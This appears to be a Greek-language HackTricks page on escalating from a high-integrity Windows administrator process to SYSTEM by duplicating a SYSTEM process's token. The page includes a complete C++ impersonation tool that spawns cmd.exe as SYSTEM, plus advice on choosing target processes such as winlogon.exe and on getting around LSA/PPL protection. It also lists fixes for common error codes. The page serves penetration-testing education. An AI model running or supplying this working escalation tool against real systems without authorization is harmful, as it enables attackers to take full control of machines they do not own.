# <span class="translation-source-anchor" id="seimpersonate-from-high-to-system"></span>SeImpersonate από High σε System

{{#include ../../banners/hacktricks-training.md}}

Αυτή η σελίδα αφορά τη **χειροκίνητη** μέθοδο μετάβασης από μια **διεργασία διαχειριστή υψηλής ακεραιότητας** σε **`NT AUTHORITY\SYSTEM`** , **ανοίγοντας μια μη προστατευμένη διεργασία SYSTEM, αντιγράφοντας το διακριτικό της και εκκινώντας μια θυγατρική διεργασία με αυτό το διακριτικό**.

Αν διαθέτετε μόνο **`SeImpersonatePrivilege`** / **`SeAssignPrimaryTokenPrivilege`** , αλλά **δεν μπορείτε να ανοίξετε μια κατάλληλη διεργασία SYSTEM**, η μέθοδος **Potato / named-pipe** είναι συνήθως πιο αξιόπιστη:

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

Αν δεν θέλετε απλώς `SYSTEM`, αλλά ένα **διακριτικό SYSTEM με όσο το δυνατόν περισσότερα δικαιώματα**, δείτε επίσης:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>Γρήγορη διαλογή

Πριν δοκιμάσετε να κλέψετε ένα διακριτικό, επαληθεύστε γρήγορα το περιβάλλον:

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege SeAssignPrimaryTokenPrivilege"
```

Πρακτικές σημειώσεις:

- Ένα διακριτικό διαχειριστή **υψηλής ακεραιότητας** αρκεί συνήθως για να **ενεργοποιήσετε το `SeDebugPrivilege`** και να ανοίξετε πολλές μη προστατευμένες διεργασίες SYSTEM.
- Η **`CreateProcessWithTokenW` απαιτεί `SeImpersonatePrivilege`** από την καλούσα διεργασία. Αν αυτό το API αποτύχει με `1314`, χρησιμοποιήστε την `CreateProcessAsUserW` αφού πρώτα αντιγράψετε ένα κύριο διακριτικό SYSTEM.
- Σε σύγχρονα Windows, το **`lsass.exe` είναι συχνά ακατάλληλος στόχος** , επειδή η **προστασία LSA / PPL** αποκλείει την πρόσβαση ακόμη και για διαχειριστές με `SeDebugPrivilege`. Προτιμήστε το **`winlogon.exe`**, το **`wininit.exe`**, το **`services.exe`** ή μια πρώιμη διεργασία **`svchost.exe`** που εκτελείται ως SYSTEM.
- Δεν έχουν όλες οι διεργασίες SYSTEM εξίσου χρήσιμο διακριτικό. Αν αποκτήσετε SYSTEM αλλά διαπιστώσετε ότι λείπουν δικαιώματα, δοκιμάστε μια διαφορετική διεργασία SYSTEM αντί να υποθέσετε ότι η τεχνική δεν λειτουργεί.

## <span class="translation-source-anchor" id="pick-the-pid-carefully"></span>Επιλέξτε προσεκτικά το PID

Ο ευκολότερος τρόπος να λειτουργήσει αξιόπιστα είναι να **επιλέξετε μια διεργασία SYSTEM της οποίας η DACL επιτρέπει πράγματι στους διαχειριστές να εξετάσουν τη διεργασία και να αντιγράψουν το διακριτικό της**.

Καλοί υποψήφιοι για αρχική δοκιμή:

- `winlogon.exe`
- `wininit.exe`
- `services.exe`
- ορισμένες πρώιμες παρουσίες του `svchost.exe` που εκτελούνται ως SYSTEM

Αποφύγετε κατά κανόνα:

- το `lsass.exe` σε κεντρικούς υπολογιστές όπου είναι ενεργοποιημένη η **προστασία RunAsPPL / LSA**
- προστατευμένες διεργασίες ή διεργασίες ευαίσθητες από άποψη ασφάλειας που επιστρέφουν `Access denied` ακόμη και μετά την ενεργοποίηση του `SeDebugPrivilege`

Μπορείτε να εξετάσετε υποψήφιες διεργασίες και τα διακριτικά/ACL τους με το **Process Explorer** ή το **Process Hacker** , εκτελώντας τα με αυξημένα δικαιώματα.

### <span class="translation-source-anchor" id="code"></span>Κώδικας

Ο παρακάτω κώδικας προέρχεται από [αυτό το άρθρο για τα διακριτικά πρόσβασης](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962). Δέχεται ένα **αναγνωριστικό διεργασίας ως όρισμα** και εκκινεί ένα κέλυφος εντολών **ως ο χρήστης** αυτής της διεργασίας.<sup>[[3]](#references)</sup>\
Εκτελώντας το σε μια διεργασία υψηλής ακεραιότητας, μπορείτε να **ορίσετε το PID μιας διεργασίας που εκτελείται ως System** (όπως οι `winlogon`, `wininit`) και να εκτελέσετε ένα `cmd.exe` ως SYSTEM.<sup>[[3]](#references)</sup>

```cpp
impersonateuser.exe 1234
```

```cpp:impersonateuser.cpp
// From https://securitytimes.medium.com/understanding-and-abusing-access-tokens-part-ii-b9069f432962

#include <windows.h>
#include <iostream>
#include <Lmcons.h>
BOOL SetPrivilege(
	HANDLE hToken,          // access token handle
	LPCTSTR lpszPrivilege,  // name of privilege to enable/disable
	BOOL bEnablePrivilege   // to enable or disable privilege
)
{
	TOKEN_PRIVILEGES tp;
	LUID luid;
	if (!LookupPrivilegeValue(
		NULL,            // lookup privilege on local system
		lpszPrivilege,   // privilege to lookup
		&luid))        // receives LUID of privilege
	{
		printf("[-] LookupPrivilegeValue error: %u\n", GetLastError());
		return FALSE;
	}
	tp.PrivilegeCount = 1;
	tp.Privileges[0].Luid = luid;
	if (bEnablePrivilege)
		tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
	else
		tp.Privileges[0].Attributes = 0;
	// Enable the privilege or disable all privileges.
	if (!AdjustTokenPrivileges(
		hToken,
		FALSE,
		&tp,
		sizeof(TOKEN_PRIVILEGES),
		(PTOKEN_PRIVILEGES)NULL,
		(PDWORD)NULL))
	{
		printf("[-] AdjustTokenPrivileges error: %u\n", GetLastError());
		return FALSE;
	}
	if (GetLastError() == ERROR_NOT_ALL_ASSIGNED)
	{
		printf("[-] The token does not have the specified privilege. \n");
		return FALSE;
	}
	return TRUE;
}
std::string get_username()
{
	TCHAR username[UNLEN + 1];
	DWORD username_len = UNLEN + 1;
	GetUserName(username, &username_len);
	std::wstring username_w(username);
	std::string username_s(username_w.begin(), username_w.end());
	return username_s;
}
int main(int argc, char** argv) {
	// Print whoami to compare to thread later
	printf("[+] Current user is: %s\n", (get_username()).c_str());
	// Grab PID from command line argument
	char* pid_c = argv[1];
	DWORD PID_TO_IMPERSONATE = atoi(pid_c);
	// Initialize variables and structures
	HANDLE tokenHandle = NULL;
	HANDLE duplicateTokenHandle = NULL;
	STARTUPINFO startupInfo;
	PROCESS_INFORMATION processInformation;
	ZeroMemory(&startupInfo, sizeof(STARTUPINFO));
	ZeroMemory(&processInformation, sizeof(PROCESS_INFORMATION));
	startupInfo.cb = sizeof(STARTUPINFO);
	// Add SE debug privilege
	HANDLE currentTokenHandle = NULL;
	BOOL getCurrentToken = OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &currentTokenHandle);
	if (SetPrivilege(currentTokenHandle, L"SeDebugPrivilege", TRUE))
	{
		printf("[+] SeDebugPrivilege enabled!\n");
	}
	// Call OpenProcess(), print return code and error code
	HANDLE processHandle = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, true, PID_TO_IMPERSONATE);
	if (GetLastError() == NULL)
		printf("[+] OpenProcess() success!\n");
	else
	{
		printf("[-] OpenProcess() Return Code: %i\n", processHandle);
		printf("[-] OpenProcess() Error: %i\n", GetLastError());
	}
	// Call OpenProcessToken(), print return code and error code
	BOOL getToken = OpenProcessToken(processHandle, MAXIMUM_ALLOWED, &tokenHandle);
	if (GetLastError() == NULL)
		printf("[+] OpenProcessToken() success!\n");
	else
	{
		printf("[-] OpenProcessToken() Return Code: %i\n", getToken);
		printf("[-] OpenProcessToken() Error: %i\n", GetLastError());
	}
	// Impersonate user in a thread
	BOOL impersonateUser = ImpersonateLoggedOnUser(tokenHandle);
	if (GetLastError() == NULL)
	{
		printf("[+] ImpersonatedLoggedOnUser() success!\n");
		printf("[+] Current user is: %s\n", (get_username()).c_str());
		printf("[+] Reverting thread to original user context\n");
		RevertToSelf();
	}
	else
	{
		printf("[-] ImpersonatedLoggedOnUser() Return Code: %i\n", getToken);
		printf("[-] ImpersonatedLoggedOnUser() Error: %i\n", GetLastError());
	}
	// Call DuplicateTokenEx(), print return code and error code
	BOOL duplicateToken = DuplicateTokenEx(tokenHandle, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, &duplicateTokenHandle);
	if (GetLastError() == NULL)
		printf("[+] DuplicateTokenEx() success!\n");
	else
	{
		printf("[-] DuplicateTokenEx() Return Code: %i\n", duplicateToken);
		printf("[-] DupicateTokenEx() Error: %i\n", GetLastError());
	}
	// Call CreateProcessWithTokenW(), print return code and error code
	BOOL createProcess = CreateProcessWithTokenW(duplicateTokenHandle, LOGON_WITH_PROFILE, L"C:\\Windows\\System32\\cmd.exe", NULL, 0, NULL, NULL, &startupInfo, &processInformation);
	if (GetLastError() == NULL)
		printf("[+] Process spawned!\n");
	else
	{
		printf("[-] CreateProcessWithTokenW Return Code: %i\n", createProcess);
		printf("[-] CreateProcessWithTokenW Error: %i\n", GetLastError());
	}
	return 0;
}
```

## <span class="translation-source-anchor" id="useful-api--access-right-notes"></span>Χρήσιμες σημειώσεις για API / δικαιώματα πρόσβασης

Το δείγμα χρησιμοποιεί το `MAXIMUM_ALLOWED`, αλλά για πραγματικές λειτουργίες είναι χρήσιμο να θυμάστε τα ελάχιστα απαραίτητα:

- Η `OpenProcessToken()` απαιτεί μόνο το **handle διεργασίας** να έχει ανοιχτεί με **`PROCESS_QUERY_LIMITED_INFORMATION`**.
- Για να χρησιμοποιήσετε την `CreateProcessWithTokenW()`, το **handle του κύριου διακριτικού** πρέπει να έχει **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`**.<sup>[[1]](#references)</sup>
- Η `DuplicateTokenEx()` πρέπει να δημιουργήσει ένα **κύριο διακριτικό** (`TokenPrimary`), όχι μόνο ένα διακριτικό πλαστοπροσωπίας.
- Αν έχετε ήδη πραγματοποιήσει πλαστοπροσωπία ως SYSTEM και η `CreateProcessWithTokenW()` εξακολουθεί να αποτυγχάνει με `1314`, δοκιμάστε αντί γι’ αυτήν την `CreateProcessAsUserW()`.

Αυτό σημαίνει ότι **συνήθως δεν χρειάζεται να ανοίξετε τη διεργασία-στόχο με `PROCESS_ALL_ACCESS` και είναι πιο θορυβώδες** από το να ζητήσετε απλώς τα δικαιώματα που απαιτούνται για την αναζήτηση του διακριτικού.

## <span class="translation-source-anchor" id="error"></span>Σφάλμα

Μερικές φορές μπορεί να προσπαθήσετε να πλαστοπροσωπήσετε το System και να μην πετύχει, εμφανίζοντας ένα αποτέλεσμα όπως το ακόλουθο:

```cpp
[+] OpenProcess() success!
[+] OpenProcessToken() success!
[-] ImpersonatedLoggedOnUser() Return Code: 1
[-] ImpersonatedLoggedOnUser() Error: 5
[-] DuplicateTokenEx() Return Code: 0
[-] DupicateTokenEx() Error: 5
[-] CreateProcessWithTokenW Return Code: 0
[-] CreateProcessWithTokenW Error: 1326
```

Αυτό σημαίνει ότι, ακόμη κι αν εκτελείστε σε επίπεδο υψηλής ακεραιότητας, **δεν έχετε αρκετά δικαιώματα** για αυτήν τη διεργασία/το διακριτικό.\
Ας ελέγξουμε τα τρέχοντα δικαιώματα Administrator στις διεργασίες `svchost.exe` με το **Process Explorer** (ή μπορείτε επίσης να χρησιμοποιήσετε το **Process Hacker**):

1. Επιλέξτε μια διεργασία `svchost.exe`
2. Κάντε δεξί κλικ --> Ιδιότητες
3. Στην καρτέλα «Ασφάλεια», κάντε κλικ στο κουμπί «Δικαιώματα» κάτω δεξιά
4. Κάντε κλικ στην επιλογή «Για προχωρημένους»
5. Επιλέξτε «Administrators» και κάντε κλικ στην επιλογή «Επεξεργασία»
6. Κάντε κλικ στην επιλογή «Εμφάνιση δικαιωμάτων για προχωρημένους»

![Κώδικας - Σφάλμα: 6. Κάντε κλικ στην επιλογή «Εμφάνιση δικαιωμάτων για προχωρημένους»](<../../images/image (437).png>)

Η προηγούμενη εικόνα περιέχει όλα τα δικαιώματα που έχουν οι «Administrators» για την επιλεγμένη διεργασία (όπως μπορείτε να δείτε, στην περίπτωση του `svchost.exe` έχουν μόνο δικαιώματα «Ερωτήματος»)

Δείτε τα δικαιώματα που έχουν οι «Administrators» για το `winlogon.exe`:

![Κώδικας - Σφάλμα: Δείτε τα δικαιώματα που έχουν οι «Administrators» για το winlogon.exe](<../../images/image (1102).png>)

Μέσα σε αυτήν τη διεργασία, οι «Administrators» μπορούν να «Διαβάσουν τη μνήμη» και να «Διαβάσουν τα δικαιώματα», πράγμα που πιθανότατα επιτρέπει στους Administrators να πλαστοπροσωπήσουν το διακριτικό που χρησιμοποιεί αυτή η διεργασία.

### <span class="translation-source-anchor" id="common-failure-causes"></span>Συνήθεις αιτίες αποτυχίας

- **`OpenProcess()` / `OpenProcessToken()` -> `5 (Access denied)`**: το DACL της διεργασίας σάς αποκλείει ή ο στόχος είναι **προστατευμένος/PPL**. Επιλέξτε άλλη διεργασία SYSTEM.
- **`DuplicateTokenEx()` -> `5 (Access denied)`**: το handle του διακριτικού σας ανοίχτηκε χωρίς επαρκή δικαιώματα ή το DACL του διακριτικού-στόχου εμποδίζει την αντιγραφή.
- **`CreateProcessWithTokenW()` -> `1314`**: ο καλών δεν έχει αυτήν τη στιγμή ενεργοποιημένο το **`SeImpersonatePrivilege`** . Δοκιμάστε να το ενεργοποιήσετε πρώτα ή χρησιμοποιήστε το `CreateProcessAsUserW()` με το διπλότυπο κύριο διακριτικό.
- **`CreateProcessWithTokenW()` -> `1326`** μετά από προηγούμενες αποτυχίες: συχνά αυτό απλώς σημαίνει ότι απέτυχε το προηγούμενο βήμα διπλασιασμού/πλαστοπροσωπίας του διακριτικού, οπότε δεν υπάρχει χρησιμοποιήσιμο κύριο διακριτικό για την εκκίνηση της θυγατρικής διεργασίας.

## <span class="translation-source-anchor" id="operator-notes"></span>Σημειώσεις χειριστή

- Αυτή η τεχνική είναι εξαιρετική όταν διαθέτετε ήδη **δικαιώματα τοπικού διαχειριστή + υψηλό επίπεδο ακεραιότητας** και θέλετε απλώς μια γρήγορη, χειροκίνητη διαδρομή προς το SYSTEM, χωρίς να θέσετε σε λειτουργία υπηρεσία ή αλυσίδα εξαναγκασμού μέσω επώνυμου σωλήνα.
- Σε ενισχυμένα περιβάλλοντα Windows 11 / Server, η **προστασία LSA είναι ολοένα και συχνότερη**, επομένως μια ροή εργασιών που θεωρεί ότι το `lsass.exe` είναι πάντα αναγνώσιμο είναι εύθραυστη. Οι **`winlogon.exe` / `wininit.exe` / `services.exe` είναι συνήθως καλύτερες πρώτες επιλογές**.<sup>[[2]](#references)</sup>
- Αν βρεθείτε σε περιβάλλον **λογαριασμού υπηρεσίας** αντί για επιφάνεια εργασίας διαχειριστή με αυξημένα δικαιώματα, η **οικογένεια Potato** συνήθως ταιριάζει καλύτερα από αυτήν τη σελίδα.



## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Microsoft: CreateProcessWithTokenW](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [SensePost: Κατάχρηση διακριτικών των Windows για παραβίαση του Active Directory χωρίς πρόσβαση στο LSASS](https://sensepost.com/blog/2022/abusing-windows-tokens-to-compromise-active-directory-without-touching-lsass/)
- [3] [Κατανόηση και κατάχρηση διακριτικών διεργασιών — Μέρος II](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962)

{{#include ../../banners/hacktricks-training.md}}
